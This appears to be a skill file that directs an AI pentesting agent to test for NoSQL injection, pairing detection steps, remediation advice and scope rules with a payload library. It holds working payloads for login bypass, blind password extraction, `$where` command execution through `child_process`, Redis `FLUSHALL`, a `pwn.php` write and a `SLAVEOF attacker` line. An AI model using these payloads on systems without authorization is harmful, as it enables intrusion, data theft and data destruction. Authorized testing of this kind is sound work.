---
skill: nosql-injection
name: NoSQL Injection Testing (Extended v2)
version: 2.0.0
category: injection
severity: high
owasp: [A03:2021]
cwe: [CWE-943]
tags: [vapt, injection, nosql, mongodb, couchdb, redis, cassandra, graphql]
mcp_tools: [send_http1_request, send_http2_request, get_proxy_history, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions, url_encode]
inputs: [target, endpoints, parameter, content_type, dbms_hint]
outputs: [findings.json, poc/, evidence/]
---

# NoSQL Injection (Extended v2)

## Purpose
Detect injection in NoSQL datastores — MongoDB, CouchDB, Redis, Cassandra,
Elasticsearch, GraphQL-backed stores — with broader payloads, encoding
bypasses, and Burp MCP integration.

## When to Use
- JSON APIs on MongoDB/CouchDB.
- Login endpoints accepting JSON.
- URL-encoded forms with `[$op]=` syntax.
- GraphQL resolvers passing input to NoSQL queries.
- Elasticsearch query DSL endpoints (`/search`, `_search`).
- Redis key/command manipulation.
- Cassandra CQL string concatenation.

## Preconditions & Signals
- JSON body accepted and passed to query.
- `[$ne]`, `[$gt]`, `[$regex]` operator syntax in query strings.
- Verbose Mongo/NoSQL errors (`MongoError`, `BSON`, `CouchDB`, `Redis`).
- Response differences on operator payloads.
- GraphQL query accepting filter objects.

## Agent Workflow
1. **Identify content type** — JSON vs URL-encoded vs GraphQL.
2. **Baseline** — normal login/query response.
3. **Operator injection (JSON)** — `{"$ne": ""}`, `{"$gt": ""}`,
   `{"$regex": ".*"}`, `{"$where": ...}`.
4. **Operator injection (URL-encoded)** — `user[$ne]=x&pass[$ne]=x`.
5. **Auth bypass** — confirm login succeeds with operator payload.
6. **JS injection via `$where`** — if reachable, `this.a == this.b`,
   `sleep(5000)`.
7. **Blind boolean** — `{"$regex": "^a"}` char-by-char extraction.
8. **Blind time-based** — `$where: "sleep(5000) || true"`.
9. **Aggregation injection** — `$lookup`, `$expr`, `$function`,
   `$accumulator` — dangerous if `$function` enabled.
10. **GraphQL — NoSQL operator injection in arguments**.
11. **Elasticsearch — query DSL injection**.
12. **Redis — command injection via key/argument**.
13. **Cassandra — CQL injection**.
14. **Confirm** — extracted canary matches.
15. **Evidence** — request/response, extracted canary, timing.

## Payload Library

**MongoDB — JSON operator injection**
```json
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}
{"username": "admin", "password": {"$ne": null}}
{"$or": [{"username": "admin"}, {"password": {"$ne": ""}}]}
{"username": {"$in": ["admin","root","administrator"]}, "password": {"$ne": ""}}
{"username": {"$exists": true}, "password": {"$exists": true}}
```

**MongoDB — nested / deep operator**
```json
{"username": {"$not": {"$eq": ""}}, "password": {"$not": {"$eq": ""}}}
{"username": {"$elemMatch": {"$ne": ""}}, "password": {"$ne": ""}}
{"username": {"$gt": ""}, "password": {"$gt": ""}, "$comment": "injected"}
```

**MongoDB — URL-encoded operator**
```
username[$ne]=x&password[$ne]=x
username[$gt]=&password[$gt]=
username[$regex]=.*&password[$regex]=.*
username=admin&password[$ne]=
username[$where]=this.password.length>0
```

**MongoDB — `$where` JavaScript**
```json
{"username": "admin", "$where": "this.password.length > 0"}
{"$where": "sleep(5000) || true"}
{"$where": "function(){ return this.username == this.password }"}
{"$where": "return (this.a == 'x')"}
{"$where": "this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id')"}
```

**MongoDB — blind regex extraction**
```json
{"username": "admin", "password": {"$regex": "^a"}}
{"username": "admin", "password": {"$regex": "^ab"}}
{"username": "admin", "password": {"$regex": "^abc"}}
```

**MongoDB — time-based blind**
```json
{"$where": "sleep(5000) || true"}
{"$where": "function(){ if (this.password[0]=='a') sleep(5000); return true; }"}
```

**MongoDB — aggregation `$function` (if enabled)**
```json
{"$expr": {"$function": {"body": "function(){ return true; }", "args": [], "lang": "js"}}}
```

**MongoDB — operator bypass via case**
```json
{"$NE": ""}
{"$Ne": ""}
```

**CouchDB — selector injection**
```json
{"selector": {"username": {"$ne": null}}}
{"selector": {"$or": [{"username": "admin"}, {"password": {"$ne": ""}}]}}
{"selector": {"username": {"$regex": ".*"}}}
```

**CouchDB — view / map injection**
```
GET /db/_design/x/_view/y?key="a"
GET /db/_all_docs?startkey="a"&endkey="z"
```

**Elasticsearch — query DSL injection**
```json
{"query": {"match": {"username": "admin"}}}
{"query": {"wildcard": {"username": "*"}}}
{"query": {"script": {"script": "doc['password'].value == 'x'"}}}
```

**Elasticsearch — search endpoint**
```
GET /_search?q=username:admin
GET /_search?q=*:*
POST /_search {"query": {"match_all": {}}}
```

**Redis — command injection**
```
*; FLUSHALL
key\r\nSET pwned 1
key\r\nCONFIG SET dir /tmp
key\r\nCONFIG SET dbfilename pwn.php
key\r\nSLAVEOF attacker 6379
```

**Cassandra — CQL injection**
```
' OR '1'='1
'; SELECT * FROM system_schema.tables; --
' UNION SELECT * FROM system_schema.users; --
```

**GraphQL — operator injection in arguments**
```graphql
query { user(filter: {username: {ne: ""}, password: {ne: ""}}) { email } }
query { user(username: "admin", password: {$ne: ""}) { email } }
mutation { login(username: "admin", password: {$gt: ""}) { token } }
```

**GraphQL — introspection / alias abuse**
```graphql
query { __schema { types { name } } }
query { a: user(id:1){ email } b: user(id:2){ email } }
```

**Filter bypass / encoding**
```
{"$ne": ""}         -> {"\u0024ne": ""}
{"$ne": ""}         -> {"$`ne`: ""} (rare)
{"$gt": ""}         -> {"$gt": null}
```

**Auth bypass end-to-end (login loop)**
```json
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Auth bypass with `{"$ne":""}` | NoSQL injection confirmed |
| `MongoError` / `BSON` error | Injection point confirmed |
| Time delay on `$where sleep` | Blind confirmed |
| Regex prefix oracle matches | Blind extraction confirmed |
| Redis/CouchDB/ES error | Confirmed |
| GraphQL resolver accepts operators | Confirmed |

## False Positives
- App validates/sanitises object types before query.
- WAF blocks operator keys.
- 500 without DB-specific error.
- Payload accepted but query unaffected.
- GraphQL schema rejects unknown fields.

## Burp MCP Hooks
- `send_http1_request` / `send_http2_request` for each probe (JSON body
  via `set_active_editor_contents` with `Content-Type: application/json`).
- `get_proxy_history` for baseline comparison.
- `send_burp_collaborator` for `$where` OOB (if the JS can reach the
  network — rare).
- `get_burp_collaborator_interactions` to confirm.
- `url_encode` for `[$ne]=` style payloads.

## Reporting
Endpoint, content type, payload, auth-bypass evidence, extracted canary,
impact (auth bypass, data disclosure, DoS), CVSS.

## Remediation
- Cast inputs to expected types before building queries.
- Reject objects/arrays where scalars are expected.
- Use Mongoose schema validation / strict types.
- Disable `$where` and server-side JS execution.
- Enforce least-privilege DB users.
- Sanitise keys starting with `$`.
- GraphQL: validate input types strictly; deny unknown fields.
- Elasticsearch: restrict script access; use query filters.
- Redis: AUTH + ACL; disallow dangerous commands.
- Cassandra: prepared statements.

## Safety & Rules
- Authorized scope only.
- Use a test account for auth bypass proof.
- Do not run `FLUSHALL`/`DROP`/destructive commands on real data.
- Cap `sleep` payloads at 5s and rate-limit.
- Do not use `$where` JS to reach the network on prod.
- Stop at proof.
- Log every request.

## References
- OWASP: "Testing for NoSQL Injection"
- CWE-943
- PortSwigger: "NoSQL injection"
- MongoDB security checklist